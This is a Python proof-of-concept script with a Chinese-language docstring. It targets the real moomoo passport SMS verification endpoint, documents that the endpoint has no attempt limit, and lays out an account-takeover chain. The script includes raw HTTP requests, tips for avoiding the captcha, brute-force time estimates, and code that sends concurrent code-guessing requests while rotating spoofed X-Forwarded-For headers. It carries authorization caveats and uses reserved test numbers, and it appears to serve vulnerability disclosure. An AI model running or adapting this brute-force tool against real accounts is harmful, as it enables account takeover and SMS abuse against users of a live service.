#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
moomoo passport /reg/verify-sms —— 6 位短信码无任何尝试次数限制（CWE-307）

【结论 / 判据】
匿名即可对该端点做无限次短信码校验：
  * 同一 code_sig 连续 26 次错码，跨 6 个伪造 X-Forwarded-For 出口 + 无 XFF，全部
    HTTP 200 {"code":25,"message":"Invalid verification code. Please get another code.","data":{"code_sig":""}}
  * 无“剩余次数”、无图形验证码、无 403/429、无账号/IP 锁定；失败不销毁 code_sig
  * 10 线程 50 请求 6.08s（8.22 req/s），50/50 均 200 + code=25
  * 03:17:46 签发的 code_sig 在 03:26:32（≈8.8 min）仍被正常校验（返回 code=25 而非 sig 过期/参数错误）
  * 对照口令面 /auth/login 有 10 次/(账号,客户端IP) 限制且 XFF 可分桶重置 —— 短信面风控显著更弱
    （KB: moomoo-passport-auth-login-chances-xff-bucket-bypass）

【利用链】
前端 semReg 逻辑：verify-sms 成功且 uid != 0 时，会携 code_sig 调 /reg/phone-quick-reg
完成“一键登录”。因此“已知手机号 + 猜中 6 位码”即可接管账号。
（/reg/phone-quick-reg 的具体参数本轮未实测，按前端 bundle 补全后再验证；勿凭猜测宣称成功。）

【前提】
1. 无需登录、无需图形验证码；
2. 一个目标手机号。复现请用 +1 保留号段 65055501xx（NANP 555-01xx 为保留号码，不会打扰真人）；
3. GET /?lang=2&type=reg 取 meta[name=csrf-token] 与 mm_csrf_frontend Cookie。

【量化】
10^6 空间 / 8.22 rps ≈ 34 小时（单 IP）；10 个出口线性缩短至 ≈3.4 小时。
实际风险取决于 code_sig / 短信码有效窗（已证 ≥8.8 min，更长窗口仍待测）。

【失败/异常对照】
- {"code":11} → 命中 TCaptcha：与 region_no + 号码形态有关。+1 十位有效 NANP 号不触发；
  +1 十一位 / +86 十一位 / +852 十位均 code=11。
- {"code":6001} → 字段名错或多带字段（domain_name / broker_id_sig / sms_sign / multi_uid_check
  等不要带）；正确字段见下。
- sig 过期会返回与 code=25 不同的错误，可与“错码”区分；若怀疑过期，重新 send-sms 取新 sig。
- /futuie/send-sms、/futuie/verify-sms 在 passport 上 404（未部署）；security.moomoo.com
  /auth/send_sms 最小体/空 ticket 返回 {"result":804,"ret_msg":"need capture"}，伪造 ticket 510014，
  XFF:127.0.0.1 仍 804 ⇒ 拿不到 code_sig，不要从该面走。

【原始请求】
# 1) send-sms
POST /reg/send-sms HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded
Cookie: mm_csrf_frontend=<cookie>; cipher_device_id=<dev>

phone_no=6505550188&region_no=%2B1&device_id=<32hex>&scene_id=9&_csrf-frontend=<csrf>
-> 200 {"code":0,"message":"成功","data":{"uid":"0","refresh_code_delay":60,"code_sig":"<96 字符 base64>"}}

# 2) verify-sms（可无限重复）
POST /reg/verify-sms HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 203.0.113.11
Cookie: mm_csrf_frontend=<cookie>

phone_no=6505550188&region_no=%2B1&device_id=<hex>&scene_id=9&domain=moomoo.com
&sms_code=000001&code_sig=<code_sig>&_csrf-frontend=<csrf>
-> 200 {"code":25,"message":"Invalid verification code. Please get another code.","data":{"code_sig":""}}

【授权】
仅对授权目标使用；优先使用保留号段；不要对真实用户发起短信轰炸或大规模猜码。
"""

import argparse
import re
import secrets
import time
from concurrent.futures import ThreadPoolExecutor

import requests

BASE = "https://passport.moomoo.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")


def new_session():
    s = requests.Session()
    # 关键：直连。走本机代理会改变出口 IP，rps 与“多出口”结论全废
    s.trust_env = False
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Origin": BASE,
        "Referer": BASE + "/?lang=2&type=reg",
    })
    return s


def bootstrap(s):
    r = s.get(BASE + "/?lang=2&type=reg", timeout=20)
    m = re.search(r'name="csrf-token"\s+content="([^"]+)"', r.text)
    if not m:
        raise SystemExit("未取到 csrf-token（页面结构可能已变）")
    return m.group(1)


def send_sms(s, phone, region, csrf, device_id):
    r = s.post(BASE + "/reg/send-sms", timeout=20, data={
        "phone_no": phone,
        "region_no": region,
        "device_id": device_id,
        "scene_id": "9",
        "_csrf-frontend": csrf,
    })
    j = r.json()
    if j.get("code") != 0:
        raise SystemExit("send-sms 失败: %s（code=11 即触发 TCaptcha）" % j)
    return j["data"]["code_sig"]


def verify(s, phone, region, csrf, device_id, code_sig, sms_code, xff=None):
    h = {}
    if xff:
        h["X-Forwarded-For"] = xff
    r = s.post(BASE + "/reg/verify-sms", timeout=20, headers=h, data={
        "phone_no": phone,
        "region_no": region,
        "device_id": device_id,
        "scene_id": "9",
        "domain": "moomoo.com",
        "sms_code": sms_code,
        "code_sig": code_sig,
        "_csrf-frontend": csrf,
    })
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"raw": r.text[:200]}


def main():
    ap = argparse.ArgumentParser(description="moomoo passport verify-sms 无尝试次数限制验证")
    ap.add_argument("--phone", default="6505550188", help="+1 保留号 65055501xx，勿用真人号")
    ap.add_argument("--region", default="+1")
    ap.add_argument("--probe", type=int, default=10, help="串行错码次数")
    ap.add_argument("--burst", type=int, default=50, help="并发错码总数")
    ap.add_argument("--concurrency", type=int, default=10)
    ap.add_argument("--xff-rotate", action="store_true", help="轮换伪造 XFF 证明与计数无关")
    ap.add_argument("--sig-age-wait", type=int, default=0, help="签发后等待 N 秒再复验旧 sig")
    args = ap.parse_args()

    s = new_session()
    csrf = bootstrap(s)
    device_id = secrets.token_hex(16)
    code_sig = send_sms(s, args.phone, args.region, csrf, device_id)
    issued = time.time()
    print("[+] code_sig=%s...(%d chars)" % (code_sig[:16], len(code_sig)))

    for i in range(args.probe):
        xff = "203.0.113.%d" % (11 + i) if args.xff_rotate else None
        st, j = verify(s, args.phone, args.region, csrf, device_id,
                       code_sig, "%06d" % i, xff)
        print("[probe %02d] HTTP %s code=%s msg=%s"
              % (i + 1, st, j.get("code"), j.get("message")))
        if j.get("code") != 25:
            print("[!] 非 code=25，可能命中/被拦截，停止:", j)
            return

    if args.sig_age_wait:
        print("[*] 等待 %ds 后复验同一 code_sig（应仍为 code=25，证失败不销毁）"
              % args.sig_age_wait)
        time.sleep(args.sig_age_wait)
        st, j = verify(s, args.phone, args.region, csrf, device_id,
                       code_sig, "111111")
        print("[sig-age %.1fs] HTTP %s code=%s msg=%s"
              % (time.time() - issued, st, j.get("code"), j.get("message")))

    def worker(i):
        return verify(s, args.phone, args.region, csrf, device_id,
                      code_sig, "%06d" % (900000 + i),
                      "198.51.100.%d" % (100 + i) if args.xff_rotate else None)

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        res = list(ex.map(worker, range(args.burst)))
    dt = time.time() - t0
    ok = sum(1 for st, j in res if st == 200 and j.get("code") == 25)
    rps = len(res) / dt if dt else 0
    print("[+] burst: %d/%d 为 HTTP200+code25, %.2fs, %.2f req/s"
          % (ok, len(res), dt, rps))
    if rps:
        print("[+] 单出口全空间 10^6 预估: %.1f 小时；N 个出口线性缩短"
              % (1e6 / rps / 3600))
    print("[+] 判据：全程无 403/429/剩余次数/captcha，且旧 sig 仍可用 ⇒ 无尝试次数限制")


if __name__ == "__main__":
    main()